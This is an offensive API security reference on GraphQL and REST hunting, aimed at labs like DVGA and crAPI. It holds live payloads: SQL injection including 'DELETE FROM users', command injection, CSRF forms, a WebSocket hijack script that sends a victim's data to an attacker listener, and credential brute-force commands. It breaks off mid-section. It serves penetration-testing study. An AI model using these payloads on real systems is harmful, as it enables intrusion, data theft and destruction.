# API Security — GraphQL & REST/OWASP API Top 10

Operator-focused reference for hunting GraphQL and REST APIs. Covers GraphQL recon/fingerprinting, DoS, information disclosure, auth bypass, injection, request forgery/hijacking, real-world reports, plus the OWASP API Security Top 10 (API1–API10) with crAPI-driven methodology, token attacks, injection payloads, WAF-evasion, and ZAP scanning. Read this when fuzzing an `/api`, `/graphql`, or REST endpoint, planning recon, or building a per-class test plan. All payloads, bypass strings, tool commands, and CVEs are preserved verbatim.

## Contents
- GraphQL — Basics, Setup & Recon
- GraphQL — DoS
- GraphQL — Information Disclosure
- GraphQL — Authentication & Authorization Bypasses
- GraphQL — Injection
- GraphQL — Request Forgery & Hijacking (CSRF / SSRF / CSWSH)
- GraphQL — Real-World Reports & Exploits
- GraphQL Testing Checklist
- REST API Recon
- OWASP API Top 10 (API1–API10)
- API Token Attacks
- REST Injection Vulnerabilities (SQLi / NoSQLi / Fuzzing)
- Evasive Maneuvers (WAF / rate-limit bypass)
- Scanning APIs with OWASP ZAP

---

# GraphQL Security

## Basics, Setup & Recon

### Key References / Cheat Sheets
- OWASP GraphQL Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html
- HackTricks GraphQL: https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/graphql
- API Security Empire (Momen Eldawakhly): https://github.com/cyprosecurity/API-SecurityEmpire
- Doyensec "GraphQL Security Overview": https://blog.doyensec.com/2018/05/17/graphql-security-overview.xhtml
- YesWeHack "How to Exploit GraphQL Endpoint"
- 0xn3va GraphQL Vulnerabilities: https://0xn3va.gitbook.io/cheat-sheets/web-application/graphql-vulnerabilities
- Practice labs: DVGA, hackmegraph (0xbigshaq), graphql-security-labs (david3107), poc-graphql (righettod), AttackDefense, TryHackMe

### GraphQL vs REST — Operator-Relevant Differences
- **Single endpoint** (e.g. `/graphql`) for all ops vs REST's many resource endpoints — one endpoint can over-expose if unsecured.
- **Method**: primarily `POST`, but also supports `GET` → GET-based queries enable **CSRF**.
- **No over/under-fetching**: client specifies exact fields → less PII bloat (security advantage), but client-driven args = injection surface.
- **Error handling gotcha**: GraphQL returns `200 OK` even on errors; real status is in the `errors` body field. Don't rely on HTTP codes.
  ```json
  { "errors": [ { "message": "Cannot query field 'usernam'. Did you mean 'username'?" } ] }
  ```
  → This is **field suggestion** leaking valid field names. Key recon oracle.
- **Schema Stitching / Federation** combine multiple schemas into one gateway → added complexity = added vuln surface.

### Communication Model & Core Components
- Client sends GraphQL query over HTTP POST.
- **Query Parser**: validates format, converts to AST, checks against schema.
- **Schema**: defines available data (Object Types like `User`/`Location`, Fields like `username`).
- **Resolvers**: fetch data — can call DB, REST APIs, cache layers, file lookups → resolver = where SSRF/injection/DoS lands.
- **Edges / node linking**: `User` can reference `Location`. Reverse links only if explicitly defined. **Two-way links → DoS risk** (recursive traversal).

#### Operation Types
- **Queries** (read): `query { users { username email } }`
- **Mutations** (write): `mutation { createUser(username:"john", email:"john@example.com") { id } }`
- **Subscriptions** (real-time, WebSocket): `subscription { userUpdates { username email } }` → vulnerable to **CSWSH** and MITM without origin validation / TLS.
- Naming convention: fields lowercase (`users`), object types Uppercase (`User`).

### Attack Surface
Seven core language components: operation type, operation name, top-level field, field argument, value, nested field, directive.

**Key vectors:**
- **Field Suggestions** — misspelled field → error reveals undocumented fields (recon).
- **Nested Queries** — deep nesting → recursive query DoS / server overload.
- **Argument Exploitation** — client-driven args carry injection payloads.

**Advanced features w/ security impact:**
- **Aliases** — rename fields; enables batching same field many times (brute-force / cost-bypass amplification).
- **Fragments** — reusable field sets; **circular fragment references → DoS**.
- **Variables** — `$variable` dynamic values; need validation.
- **Directives** — `@skip`, `@include`, `@deprecated`, `@specifiedBy` modify field behavior.

**Type system** (each = surface): Objects, Scalars (ID/Int/Float/String/Boolean + custom), Enums, Unions, Interfaces, Inputs.

**Introspection meta-types** (leak full schema if unauthenticated/misconfigured): `__Schema`, `__Type`, `__TypeKind`, `__Field`, `__InputValue`, `__EnumValue`, `__Directive`.

### Reconnaissance

#### Common Endpoints (fuzz list)
```
/graphql        /graphiql       /v1/graphql     /v2/graphql     /v3/graphql
/v1/graphiql    /v2/graphiql    /v3/graphiql    /playground     /v1/playground
/v2/playground  /api/v1/playground  /api/v2/playground  /api/v3/playground
/console        /api/graphql    /api/graphiql   /explorer       /api/v1/graphql
/api/v2/graphql /api/v3/graphql /api/v1/graphiql /api/v2/graphiql /api/v3/graphiql
/graphql.php    /graphql/console /api           /graphql/api    /graphql/graphql
/graphql/v1     /graphql/v2     /gql            /graphql-playground  /altair
/query          /graphql/query  /graphql-explorer  /public/graphql
/private/graphql /internal/graphql
```

#### Detection — Response Fingerprints
- Valid query → `data` field. Invalid → `errors` field.
- GET with no query string returns the telltale:
  ```bash
  curl -X GET http://localhost:5013/graphql
  {"errors":[{"message":"Must provide query string."}]}
  ```
- Nmap grep for that string:
  ```bash
  nmap -p 5013 -sV --script=http-grep --script-args='match="Must provide query string", http-grep.url="/graphql"' localhost
  ```

#### `__typename` Meta-field Detection
Returns object type name; works against the query root too — strongest universal detector.
```graphql
query { pastes { __typename } }
# "__typename": "PasteObject"
```
```bash
# Nmap GET-based detection
nmap -p 5013 -sV --script=http-grep --script-args='match="__typename",http-grep.url="/graphql?query=\{__typename\}"' localhost
# Multiple targets
nmap -p 5013 -iL hosts.txt -sV --script=http-grep --script-args='match="__typename", http-grep.url="/graphql?query=\{__typename\}"'
# POST-based via cURL
curl -X POST http://localhost:5013/graphql -d '{"query":"{__typename }"}' -H "Content-Type: application/json"
# Bash loop over hosts
for host in $(cat hosts.txt); do
    curl -X POST "$host" -d '{"query":"{__typename }"}' -H "Content-Type: application/json"
done
```

#### Implementation Fingerprinting (graphw00f)
Different servers = different default configs / known weaknesses. Implementations → language: Apollo/Yoga (TS), Graphene/Ariadne/Strawberry/Tartiflette (Python), graphql-ruby (Ruby), graphql-php (PHP), graphql-go (Go), graphql-java/HyperGraphQL (Java), Sangria (Scala), Juniper (Rust).
```bash
cd ~/graphw00f
python3 main.py -d -t http://localhost:5013
python3 main.py -d -t http://localhost:5013 -w wordlist.txt
```

#### Detect IDE/Explorer (EyeWitness)
```bash
eyewitness --web --single http://localhost:5013/graphiql -d dvga-report
echo 'http://localhost:5013/graphiql' > urls.txt
eyewitness --web -f urls.txt -d dvga-report
```

#### Introspection
Default-enabled state per implementation (Table 4-2):

| Language | Implementation | Introspection Default | Disable Option |
|---|---|---|---|
| Python | Graphene | Enabled | No |
| Python | Ariadne | Enabled | Yes |
| PHP | graphql-php | Enabled | Yes |
| Go | graphql-go | Enabled | No |
| Ruby | graphql-ruby | Enabled | Yes |
| Java | graphql-java | Enabled | No |

> Graphene & graphql-go & graphql-java have **No disable option** → introspection often left on.

Minimal introspection query:
```graphql
query { __schema { types { name } } }
```
Nmap NSE introspection scan:
```bash
nmap --script=graphql-introspection -iL hosts.txt -sV -p 5013
```
- **GraphQL Voyager** (https://ivangoncharov.github.io/graphql-voyager) — paste introspection JSON / SDL to visualize schema relationships.
- **SpectaQL** (https://github.com/anvilco/spectaql) — generate static docs from an SDL file (queries, mutations, subscriptions, types, fields).
- **Clairvoyance** — reconstruct schema when introspection is **disabled** by abusing field-suggestion error messages with a wordlist (production-safe recon).

### Lab Setup (DVGA)
```bash
sudo apt install -y docker.io
sudo systemctl enable docker --now
git clone -b blackhatgraphql https://github.com/dolevf/Damn-Vulnerable-GraphQL-Application.git
cd Damn-Vulnerable-GraphQL-Application
sudo docker build -t dvga .
sudo docker run -t --rm -d --name dvga -p 5013:5013 -e WEB_HOST=0.0.0.0 dvga
sudo docker container ps
```
- Access: `http://localhost:5013` (Pastebin-like; pastes have title/content/author metadata).
- Confirm via Altair against `http://localhost:5013/graphql`: `query { systemHealth }`.

### GraphQL Tooling Cheat Sheet
- **Burp Suite** — intercept/modify/replay GraphQL; embedded browser auto-configures proxy; intercept `http://localhost:5013/graphiql`.
- **Clairvoyance** — schema recovery via field suggestions when introspection off. `python3 -m clairvoyance -h`
- **InQL** (Doyensec) — introspection-based testing, schema export; also Burp BApp ("Introspection GraphQL Scanner"). `sudo python3 setup.py install`
- **graphw00f** — server implementation fingerprinting.
- **BatchQL** (assetnote) — batching flaws: DoS, CSRF, info disclosure (multiple queries per HTTP request). `python3 batch.py -h`
- **Nmap** + `graphql-introspection.nse` — copy to `/usr/share/nmap/scripts`.
- **Commix** — automated command-injection exploitation (incl. GraphQL args). `sudo apt install commix -y`
- **graphql-path-enum** (Rust) — find paths to data in schema → **authorization-flaw discovery** (alternate paths to sensitive objects).
  ```bash
  wget "https://gitlab.com/dee-see/graphql-path-enum/-/jobs/artifacts/v1.1/raw/target/release/graphql-path-enum?job=build-linux" -O graphql-path-enum
  chmod u+x graphql-path-enum
  ```
- **EyeWitness** — headless screenshots of GraphQL IDEs/playgrounds.
- **GraphQL Cop** (dolevf) — audit for info disclosure & DoS. `python3 graphql-cop.py -h`
- **CrackQL** (nicholasaleks) — brute-force using GraphQL features (aliases/batching) to optimize dictionary attacks. `python3 CrackQL.py -h`

---

## GraphQL DoS

Exploit GraphQL's query language to exhaust server resources. All vectors are amplification attacks — small request, huge processing cost.

### Circular / Recursive Queries
Bidirectional schema relationships (e.g. `Paste.owner` ↔ `Owner.pastes`) let you nest infinitely. Response grows exponentially with each loop.
```graphql
query {
  pastes { owner { pastes { owner { pastes { owner { name } } } } } }
}
```

### Circular Introspection
Built-in introspection schema is itself circular: `__Schema.types → [__Type]`, `__Type.fields → [__Field]`, `__Field.type → __Type`. Abusable whenever introspection is enabled.
```graphql
query {
  __schema { types { fields { type { fields { type { fields { name } } } } } } }
}
```

### Field Duplication
Repeating a field forces repeated server-side processing even though the response is consolidated to one value. Bypass with query cost analysis only.
```graphql
{ user { id email email email } }
```

### Alias Overloading
Aliases let you call the same (often expensive/state-changing) resolver many times in one query.
```graphql
query {
  one:systemUpdate two:systemUpdate three:systemUpdate four:systemUpdate five:systemUpdate
}
```
Chain aliases **with** circular queries for compounded impact (`q1:pastes{...} q2:pastes{...}`).

### Directive Overloading
Stack many directives on a field to exhaust the query parser. Directive name can be arbitrary text (e.g. `@aa`, `@dos`).
```graphql
query { pastes { title @aa@aa@aa@aa  content @aa@aa@aa@aa } }
```
Exploit script (Black-Hat-GraphQL ch05) multiplies a directive, runs 300 threads in an infinite loop:
```bash
python3 exploit_directive_overloading.py http://localhost:5013/graphql 30000
```

### Circular Fragments
Fragments referencing each other → infinite loop.
```graphql
query CircularFragment { pastes { ...Start } }
fragment Start on PasteObject { title content ...End }
fragment End on PasteObject { ...Start }
```

### Object Limit Overriding
Override pagination/array limits via args `limit`, `offset`, `first`, `last`, `max`, `total`, `filter`. Without server-side caps a query can return the entire dataset → DB-level DoS.
```graphql
query { pastes(limit: 100000, public: true) { content } }
```
→ `SELECT content FROM pastes WHERE public = true LIMIT 100000`. Use introspection/trial queries to discover supported args.

### Array-Based Query Batching
Multiple queries in one HTTP request bypasses rate-limiting and amplifies every other DoS vector.
```
[ query { ipAddr title content } query { ipAddr title content } ]
```

### DoS Tooling
```bash
# Detect array-based + alias-based batching
cd BatchQL && python3 batch.py -e http://localhost:5013/graphql

# Generate circular/cycle queries from introspection
inql -f introspection_query.json --generate-cycles -o dvga_cycles
inql -t http://localhost:5013/graphql --generate-cycles -o dvga_cycles
for host in $(cat hosts.txt); do inql -t "$host" --generate-cycles; done

# Audit for DoS vectors
python3 graphql-cop.py -t http://localhost:5013/graphql
```
Also: manual SDL review for circular relationships; **GraphQL Voyager** to visualize schema relationships.

### DoS Defenses (to recognize when present)
Query cost analysis; query depth limits; alias/array-batching limits; field-duplication limits; returned-record limits; query allow-lists; Automatic Persisted Queries (APQ); execution timeouts; WAFs; gateway proxies merging schemas + enforcing policy. Note: stateless cost analysis is bypassable.

---

## GraphQL Information Disclosure

### Schema Exposure via Introspection
Introspection is **enabled by default** → reveals full data structure. Map with **InQL**.

### Bypassing Disabled Introspection
- **Non-prod environments** — dev/staging subdomains often leave introspection on.
- **`__type` meta-field** — WAFs block `__schema` but often miss `__type`.
- **Field suggestions** — misspelled field names trigger "did you mean" corrections that leak schema. Exploit with **Clairvoyance** (dictionary-driven).
- **Field stuffing** — inject lists of common field names (`password`, `apiKey`, `token`) to discover hidden sensitive fields.
- **Type stuffing** — guess type names (UpperCamelCase convention) to find valid types + their fields.

### Verbose Errors
Leak SQL statements, DB column names, stack traces with file paths.

### GET Request Exposure
Queries over GET land in URLs → browser history, Referer headers, proxy caches. Test PII transmission via GET.

Tools: InQL, Clairvoyance, CeWL (wordlist gen), Burp Suite.

---

## GraphQL Authentication & Authorization Bypasses

GraphQL has **no built-in authN/authZ** — devs implement it, so coverage is inconsistent.

- **In-band** controls (inside the GraphQL schema) = larger attack surface, more bypassable. **Out-of-band** (external gateway) = more secure.

### Auth Mechanisms to Recognize
- **HTTP Basic**: `Authorization: Basic <base64>`. Decode: `echo "<b64>" | base64 -d`.
- **OAuth 2.0 + JWT**: classic `alg:none` signature bypass; weak/missing signature verification → forgery. Decode header/payload with base64.
- **GraphQL Modules / GraphQL Shield**: schema-level authZ libs.
- **Custom directives**: `@auth(requires:String)`, `@protect(role:String)`, `@hasRole(role:String)`.
- **IP allow-lists**: spoof with `X-Forwarded-For`:
```bash
curl -X POST http://localhost:5013/graphql -d '{"query":"{__typename }"}' \
  -H "Content-Type: application/json" -H "X-Forwarded-For: 10.0.0.1"
```

### Detecting the Auth Layer
- **Canary queries** + error-message analysis.
- Look for mutations: `login`, `signup`, `register`, `createUser`, `createAccount`.
- Error → implementation map:
  - "Authorization header is required..." → OAuth2 Bearer + JWT
  - "Not Authorised!" → GraphQL Shield
  - "Not logged in / Auth required / API key is required" → GraphQL Modules
  - "Invalid token! / Invalid role!" → graphql-directive-auth

### Exploiting AuthN
- **Batched brute-force** (bypasses rate limits) — aliases of `login` with many user/pass combos in one request.
```graphql
mutation {
  alias1: login(username:"admin", password:"admin") { accessToken }
  alias2: login(username:"admin", password:"password") { accessToken }
  ...
}
```
- **CrackQL** automates credential/field/arg brute-forcing:
```bash
python3 CrackQL.py -t http://localhost:5013/graphql -q sample-queries/login.graphql \
  -i sample-inputs/usernames_and_passwords.csv --verbose
```
- **Bypass allow-listed operation names**: keep an allowed `operationName` but swap the body to a sensitive op (allow-lists keyed on name only):
```graphql
mutation RegisterAccount {
  withdrawal(amount: 100.00, from: "ACT001", dest: "ACT002") { confirmationCode }
}
```
- **JWT forgery**: if signature unverified, forge tokens; watch for secrets embedded in payload (e.g. `"api_token":"API_SECRET_PASSWORD"`).

### Exploiting AuthZ
- **Path enumeration** — find all routes to an object type (some paths protected, others not):
```bash
./graphql-path-enum -i introspection.json -t PasteObject
```
- **Field stuffing** to reach unauthorized fields.
- **Inconsistent protection** — e.g. `pastes` is protected but `paste` / `readAndBurn` are not. Always test sibling/singular/alternate resolvers for the same data.

---

## GraphQL Injection Vulnerabilities

### Injection Surface
Query arguments, field arguments (e.g. `capitalize`), directive arguments, operation names (spoof to evade audit logging), and mutation input entry points (`createPaste`, update/delete).

Discover directives:
```graphql
query GetDirectives { __schema { directives { name description locations } } }
```

### SQL Injection
Target string args with filter-like names. Manual quote probe:
```graphql
query { pastes(filter:"My First Paste' or 1=1--") { title content } }
```
Mutation-based destructive example (stacked):
```graphql
mutation { createPaste(content: "content'); DELETE FROM users; --") { paste { id ipAddr } } }
```
Automated:
```bash
sqlmap -r request.txt --dbms=sqlite --tables
```
Types: blind, boolean-based, error-based, time-based.

### OS Command Injection
```graphql
query { systemDebug(arg:"; uptime") }
```
```bash
commix --url="http://127.0.0.1:5013/graphql" \
  --data='{"query":"query{systemDebug(arg:\"test \")}"}' -p arg
```

### XSS (Reflected / Stored / DOM)
Inject JS into mutation/query input fields; check reflection in responses or persistence for other users.
```graphql
query { hello(msg:"<script>alert('XSS')</script>") }
```
Review resolver functions to confirm sink + sanitization.

---

## GraphQL Request Forgery & Hijacking

### CSRF
- State-changing ops (email/password change, transfers, disabling security) are targets.
- HTML forms support only GET/POST. GraphQL servers **sometimes accept operations over GET** → if any GET endpoint performs state change, that's a CSRF bug.
- Mitigation = anti-CSRF tokens (+ SameSite).

Locate state-changers via introspection:
```graphql
query { __schema { mutationType { fields { name } } } }
query { __schema { queryType { fields { name } } } }
```
Look for `createUser`, `importPaste`, `editPaste`, `uploadPaste`, `deletePaste`, `createPaste`, even query-side `deleteAllPastes`.

**POST-based PoC** (auto-submit hidden form):
```html
<form id="auto_submit_form" method="POST" action="http://localhost:5013/graphql">
  <input type="hidden" name="query" value="mutation { createPaste(title:&quot;CSRF&quot;,content:&quot;content&quot;,public:true, burn:false){ paste { id content title burn }}}"/>
  <input type="submit" value="Submit">
</form>
```

**GET-based PoC** — link/img/auto-form:
```bash
curl -X GET "http://localhost:5013/graphql?query=mutation%20%7B%20__typename%20%7D"
# → "Can only perform a mutation operation from a POST request."
```
```html
<a href="http://localhost:5013/graphql?query=mutation{someSensitiveAction}"/>
<img src="http://localhost:5013/graphql?query={deleteAllPastes}" style="display:none;" />
```
Stored/HTML-injection variant — embed an img CSRF in a paste body so it fires on any viewer:
```graphql
mutation { createPaste(content:"<img src=\"http://localhost:5013/graphql?query={deleteAllPastes}\"></img>", title:"CSRF", public:true, burn:false) { paste { id content } } }
```
Automate detection:
```bash
python3 batch.py -e http://localhost:5013/graphql | grep -i "CSRF"
python3 graphql-cop.py -t http://localhost:5013/graphql | grep -i "CSRF"
```

### SSRF
Request fields that fetch URLs let the server reach internal services / cloud metadata, including XSPA (cross-site port attack) for internal port probing. Mitigation = validate/sanitize URL inputs, restrict request scope.

### CSWSH (Cross-Site WebSocket Hijacking)
WebSocket handshakes lacking anti-CSRF tokens + cookie auth → forge messages with victim's session and exfiltrate subscription data. Recon subscription names:
```graphql
query { __schema { subscriptionType { fields { name } } } }
```
Exfil PoC (victim's browser opens WS, forwards subscription data to attacker listener):
```javascript
ws = new WebSocket('ws://localhost:5013/subscriptions');
ws.onopen = e => ws.send(JSON.stringify({type:'start', payload:{query:'subscription getPaste {paste { id title content ipAddr userAgent public owner {name} } }'}}));
ws.onmessage = e => fetch('http://localhost:4444/?'+e.data, {mode:'no-cors'});
```
WebSocket can also bypass a WAF and leak the schema via `graphql-ws` subprotocol:
```javascript
ws = new WebSocket("wss://target/graphql", "graphql-ws")
ws.onopen = () => ws.send(JSON.stringify({type:"GQL.START", id:"1",
  payload:{extensions:{}, query:`{ __schema { _types { name } } }`}}))
```

---

## GraphQL Real-World Reports & Exploits

### Paywall Bypass
Introspection-enabled target exposed the premium-feature mutation; calling it directly via API bypassed the GUI paywall. E.g. `changeUsersOrgRole` mutation at `POST /t/graphql/org/{orgID}?q=ChangeUsersOrgRole` with `loginIds`/`orgRole` variables — escalated role directly.

### DoS Cases
- **HackerOne** — no character limit on query input → large-payload DoS (despite docs claiming a limit).
- **CS Money** — ReDoS via regex in `q` arg. Null-byte probe leaked regex logic:
```graphql
query { search(q: " )", lang: "en") { ... } }
```
Error: `value (?=.* ) must not contain null bytes` — confirms input injected into server-side regex.
- **GitLab** — circular introspection (two fragments referencing each other on `__Schema`) froze server.
- **Magento** — alias + field duplication (`full_name_english` repeated 1000s of times across aliases).
- **WPGraphQL** — array-based batching for field duplication:
```python
payload = 'content \n comments { \n nodes { \n content } }' * FORCE_MULTIPLIER
query = {'query':'query { posts { nodes { ' + payload + '} } }'}
r = requests.post(WORDPRESS_URL, json=[query]*CHAINED_REQUESTS)
```
- **Agoo** — circular fragments on `__Schema` directives → infinite loop.

### Broken Authorization
- **GitLab** — deactivated users still read data via GraphQL.
- **Shopify** — unprivileged staff modified customer email.
- **HackerOne** — disclosed allowed-hacker count via Team object; disclosed payment transaction count.
- **GitLab** — read private notes blocked in REST but exposed in GraphQL:
```graphql
query { project(fullPath:"username16/ci-test"){ issue(iid:"1"){ descriptionHtml notes { edges { node { bodyHtml system author { username } body } } } } } }
```

### Information Disclosure
- **GitLab** — user enumeration: `query { users { nodes { id name username } } }`.
- **Nuri** — introspection accessible via WebSocket.

### Injection
- **HackerOne** — SQLi in a GET query parameter.
- **Apache SkyWalking** — SQLi in an object argument (unsanitized SQL build):
```graphql
query SQLi($d: Duration!) { getLinearIntValues(metric:{name:"all_p99", id:"') UNION SELECT 1,CONCAT('~','9999999999','~')--"}, duration:$d) { values { value } } }
```
- **GraphQL Playground** — XSS (malicious type name as injection vector).

### CSRF
- **GitLab** — GET-method mutation CSRF (`createSnippet`) via auto-submitting form with `query` + `variables` params.

---

## GraphQL Testing Checklist

### Reconnaissance
- [ ] Port scan with Nmap to find web app ports.
- [ ] Detect GraphQL endpoints with **Graphw00f**.
- [ ] Fingerprint server (Graphw00f fingerprint mode).
- [ ] Check MITRE CVE database for the server engine.
- [ ] Review the **GraphQL Threat Matrix** for security features.
- [ ] Find GraphQL IDEs (GraphiQL/Explorer) with **EyeWitness**.
- [ ] Send introspection query; document queries, mutations, subscriptions.
- [ ] Visualize introspection with **GraphQL Voyager**.

### Denial of Service
- [ ] Review SDL for bidirectional relationships.
- [ ] Test circular queries/fragments, field duplication, alias + directive overloading, query batching, pagination object-limit override.

### Information Disclosure
- [ ] Field stuffing if introspection disabled.
- [ ] Trigger debug errors with malformed queries.
- [ ] Look for tracing details in responses.
- [ ] Test PII transmission via GET.

### Authentication & Authorization
- [ ] Access API without auth headers.
- [ ] Access restricted fields via alternate paths.
- [ ] Access API via both GET and POST.
- [ ] Test JWT signature validation.
- [ ] Brute-force via alias/array batching with CrackQL or Burp.

### Injection
- [ ] Test query args, field args, directive args, operation names.
- [ ] SQLi via SQLmap.
- [ ] OS command injection via Commix.

### Forging Requests (CSRF)
- [ ] Check for anti-CSRF tokens; explore token bypass.
- [ ] Test GET-based queries/mutations.
- [ ] Test POST-based state changes.

### Hijacking (CSWSH)
- [ ] Check WebSocket subscription support.
- [ ] Validate Origin header during handshakes.

---

# REST API Security / OWASP API Top 10 (sec-88, Mosaad Sallam)

Reference for hunting REST/GraphQL APIs. Lab target throughout is **crAPI** (apisec.ai). Tooling: Burp Suite, Postman + Collection Runner, Wfuzz, jwt_tool, Kiterunner, OWASP ZAP, Amass, Nmap, Gobuster, Param Miner.

## REST API Recon

### Directory & subdomain indicators
- URL paths that signal an API: `/api`, `/api/v1`, `/v1`, `/v2`, `/v3`, `/rest`, `/swagger`, `/swagger.json`, `/doc`, `/docs`, `/graphql`, `/graphiql`, `/altair`, `/playground`.
- Subdomains: `api.target.com`, `uat.`, `dev.`, `developer.`, `test.`.
- Watch responses for tells like `{"message": "Missing Authorization token"}`.

### Third-party / OSINT sources
- GitHub, Postman Explore, ProgrammableWeb API Directory, APIs Guru, Public-APIs GitHub project, RapidAPI Hub.

### Passive recon
- **Google dorks:**
```
inurl:"/wp-json/wp/v2/users"
intitle:"index.of" intext:"api.txt"
```
- **GitDorking:** hunt for `swagger.json`; run **Trufflehog** for committed secrets.
- **Shodan:**
```
hostname:"targetname.com"
"content-type: application/json"
```
- **Wayback Machine:** diff historical API docs → find Zombie APIs → feeds Improper Assets Management testing.

### Active recon
```bash
# Nmap service/script scan
nmap -sC -sV [target/range] -oA nameofoutput

# OWASP Amass (config file holds API keys)
amass enum -active -d target-name.com | grep api

# Gobuster dir brute (API wordlist), filter 302
gobuster dir -u https://targetaddress/ -w /usr/share/wordlists/api_list/common_apis_160 -x 200,202,301 -b 302

# Kiterunner — endpoint/route discovery
kr scan HTTP://127.0.0.1 -w ~/api/wordlists/data/kiterunner/routes-large.kite
kr brute <target> -w ~/api/wordlists/data/automated/nameofwordlist.txt
```

## OWASP API Top 10

### API1: Broken Object Level Authorization (BOLA)
App fails to enforce access control on objects/resources. Three exploit ingredients:
1. **Resource ID** — identifier of the target object.
2. **Knowledge of requests** — which calls reach protected resources.
3. **Weak controls** — authz that doesn't stop cross-user access.

**Methodology:**
- Create **two accounts (A and B)**. From A's session, request B's resource IDs by **swapping/substituting auth tokens between accounts**.
- Hunt for: resource IDs, user identifiers, usernames, JWTs, ID-based downloadable resources.
- **Chain BOLA + Excessive Data Exposure** for a potent confidentiality PoC.

### API2: Broken Authentication

#### Password brute-force
Tools: **Mentalist** (github.com/sc0tfree/mentalist), **CUPP** (github.com/Mebus/cupp). Wordlist `rockyou.txt`:
```bash
gzip -d /usr/share/wordlists/rockyou.txt.gz
```
Wfuzz login attack (`FUZZ` = injection point, hide 405 noise):
```bash
wfuzz -d '{"email":"a@email.com","password":"FUZZ"}' \
  -H 'Content-Type: application/json' \
  -z file,/usr/share/wordlists/rockyou.txt \
  -u http://127.0.0.1:8888/identity/api/auth/login --hc 405
```
- Useful Wfuzz flags: `-H` headers, `-d` POST body, hide filters `--hc/--hl/--hw/--hh`. Valid creds show as 200.

#### Password spraying
- Simple guesses: `QWER!@#$`, `Password1!`.
- Target-tailored (Cap + number + org detail + symbol):
```
Summer2022!
Spring2022!
QWER!@#
March212006!
July152006!
Twitter@2022
JPD1976!
Dorsey@2022
```
- **Maximize the user list** (built during recon / excessive-data-exposure) to raise hit odds.
- **Base64 gotcha:** some APIs base64-encode the auth payload (not a security control — backend compares encoded). Adjust Intruder/Wfuzz to base64-encode payloads.

#### Other test points (mindmap)
- Weak JWT & password policies, credential stuffing, secrets in URL params, missing password confirmation, weak encryption keys, captcha/API-key/token attacks.

### API3: Broken Object Property Level Authorization (incl. Mass Assignment & Excessive Data Exposure)

#### Excessive Data Exposure
Response returns more than requested; sensitive fields leak. Example — querying one user leaks an admin object:
```http
GET /api/v1/user?=CloudStrife
```
```json
200 OK HTTP 1.1
{"id":"5501","fname":"Cloud","lname":"Strife","privilege":"user",
 "representative":[{"name":"Don Coreneo","id":"2203","email":"dcorn@gmail.com",
   "privilege":"admin","MFA":false}]}
```
- Hunt via Swagger: inspect `GET /identity/api/v2/user/dashboard`, `GET /community/api/v2/community/posts/recent`; note object key names (`id`,`name`,`email`); replay in Repeater to surface hidden sensitive fields.
- Test by **adding params** with **Param Miner** to find undocumented leaky properties.

#### API doc conventions (request crafting)
- Path var: `/user/:id` or `/user/{id}`. Optional input: `/api/v1/user?find=[name]`. Enumerated values: `"blue" | "green" | "red"`.

#### Mass Assignment
Send privileged fields the server blindly binds. On **account registration / profile / group / company update** requests:
```json
"isadmin": true
"isadmin": "true"
"admin": 1
"admin": true
```
Methodology:
1. Intercept the registration request (Burp) → Repeater; capture a clean **baseline** first.
2. Inject admin-flag variables; analyze responses for success.
3. **Intruder** cluster-bomb over the key (`isadmin`) and value (`true`) positions.
4. **Param Miner**: right-click request → mine params → Extender ▸ Param Miner ▸ Output → feed discovered params back and fuzz.
- Beyond admin: add `"org"` (or group) variable and fuzz its value to reach **other organizations/tenants**.
- Hunting: target requests that **accept user input AND modify objects**; duplicate into a separate test collection to avoid corrupting state.

### API4: Unrestricted Resource Consumption
Missing limits → DoS / financial drain. Test limits on: execution timeouts, max allocable memory, max file descriptors/processes, max upload size, operations per request, records per page, third-party spending caps.

### API5: Broken Function Level Authorization (BFLA)
Perform actions of other roles (alter/delete others' data). Test:
- Fuzz for **administrative functions/endpoints**.
- **Change HTTP method** on sensitive calls.
- Test **anonymous** access to auth-required functions.

### API6: Unrestricted Access to Sensitive Business Flows
Abuse-prone flows (purchase, signup, comment) accessed at scale harm the business. Read docs, model the business logic, identify automatable abuse.

### API7: Server-Side Request Forgery (SSRF)
- **In-band:** server returns the fetched URL's data directly.
- **Blind:** no data returned → confirm with **Burp Collaborator** / **webhook.site**.

**Detection points:**
- Full URLs or paths in POST bodies/params; URLs in headers (e.g. `Referer`); any user input that makes the server fetch a resource.

**Methodology:**
1. Intercept in Burp; baseline in Repeater.
2. Blind → plant external OOB monitor (Collaborator/webhook.site).
3. Pair payloads with **Pitchfork** (Intruder).
4. Flag anomalies: unexpected status codes, length variations.
5. Confirm blind hits via the monitoring-service logs.

### API8: Security Misconfiguration
Check: CORS misconfig, stack traces / verbose errors, outdated systems, exposed storage, insecure default configs, third-party component vulns.

### API9 / Improper Assets (Inventory) Management
Unsupported/zombie/shadow API versions and endpoints.

**Discovery & testing (Postman-driven):**
1. Establish baseline versioning (path/params/headers); add a Postman test asserting **200**.
2. Run unauthenticated baseline scan via **Collection Runner**; save responses.
3. **Find & Replace** the version segment with a collection variable; set env var `ver` and iterate values: `v1, v2, v3, mobile, internal, test, uat`.
4. Re-run Collection Runner per value; flag anomalies — esp. **non-existent paths returning 200**.
5. Investigate sensitive flows (e.g. password reset) across versions; an old version may **lack rate-limiting / OTP limits**.
6. Brute-force the weak version (e.g. OTP):
```bash
wfuzz -d '{"email":"hapihacker@email.com", "otp":"FUZZ","password":"NewPassword1"}' \
  -H 'Content-Type: application/json' \
  -z file,/usr/share/wordlists/SecLists-master/Fuzzing/4-digits-0000-9999.txt \
  -u http://crapi.apisec.ai/identity/api/auth/v2/check-otp --hc 500
```
7. Repeat as an authenticated user to confirm.

### API10: Unsafe Consumption of APIs
Treat third-party APIs as untrusted input. Steps: (1) identify all consumed APIs; (2) assess each one's security posture; (3) simulate SQLi / XSS / DoS against them.

## API Token Attacks

### Burp Sequencer — token entropy
1. Proxy the auth request to Burp → send to **Sequencer**.
2. **Live Capture** thousands of tokens; define the custom token location in the response.
3. "Analyze now" for early results; evaluate randomness/complexity; look for sequential/predictable generation.
- crAPI tokens analyze as sufficiently random. Use **Manual load** with the "bad tokens" set (Hacking-APIs GitHub repo) to see what weak generation looks like.

### JWT attacks (jwt_tool)
```bash
# Run all common JWT attacks (playbook mode -M pb)
jwt_tool -t http://target-name.com/ -rh "Authorization: Bearer JWT_Token" -M pb
jwt_tool -t http://127.0.0.1:8888/identity/api/v2/user/dashboard -rh "Authorization: Bearer eyJhbGciOiJIUzUxMiJ9..."
```
Attack types:
